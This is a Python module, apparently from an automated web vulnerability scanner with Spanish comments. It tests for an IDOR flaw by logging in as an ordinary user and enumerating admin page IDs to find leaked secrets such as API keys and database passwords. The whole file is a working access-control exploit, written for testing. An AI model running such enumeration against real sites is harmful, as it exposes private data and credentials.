"""IDOR: un usuario sin privilegios enumera IDs de paginas y accede a
recursos privados de otros (notas de admin, secretos)."""
from attacks import exploit

KEY = "idor"
SHARED_SESSION = True   # requiere login user


# Marcadores de contenido privado/admin que un 'user' no deberia ver
INDICATORS = ["admin-notes", "API_KEY", "DB_PASSWORD", "STRIPE_SECRET",
              "Pagina Privada", "Página Privada", "Notas privadas",
              "Notas del Admin", "sk-kirby", "secret_kirby"]


def run(attacker):
    attacker._start_clock()
    if not attacker._login_as("user", "password123"):
        return attacker._fail(
            KEY, f"{attacker.base_url}/admin/pages/edit/3",
            description="No se pudo autenticar como user.")

    ids = attacker.payloads(KEY) or [3]
    last_url = ""
    for pid in ids:
        url = f"{attacker.base_url}/admin/pages/edit/{pid}"
        last_url = url
        r = attacker._get(url)
        if r is None or r.status_code != 200:
            continue
        found = [i for i in INDICATORS if i in r.text]
        if found:
            result = attacker._ok(
                KEY, url, payload=f"id={pid} (recurso privado de admin)",
                snippet=f"User normal accedio a id={pid}: {', '.join(found)}",
                description="El endpoint no verifica propiedad ni rol; un "
                            "usuario sin privilegios lee paginas privadas "
                            "enumerando el ID.",
                evidence={"accessed_id": pid, "indicators_found": found,
                          "http_status": r.status_code},
            )
            # Un IDOR que expone un registro es un bug; uno que expone la
            # tabla entera es una fuga. La diferencia se mide enumerando.
            return exploit.attach(result, exploit.idor_impact(
                attacker,
                f"{attacker.base_url}/admin/pages/edit/{{id}}",
                INDICATORS))
    return attacker._fail(KEY, last_url, payload="id enumeration",
                          description="Ningun ID expuso contenido privado "
                                      "(control de acceso efectivo).")
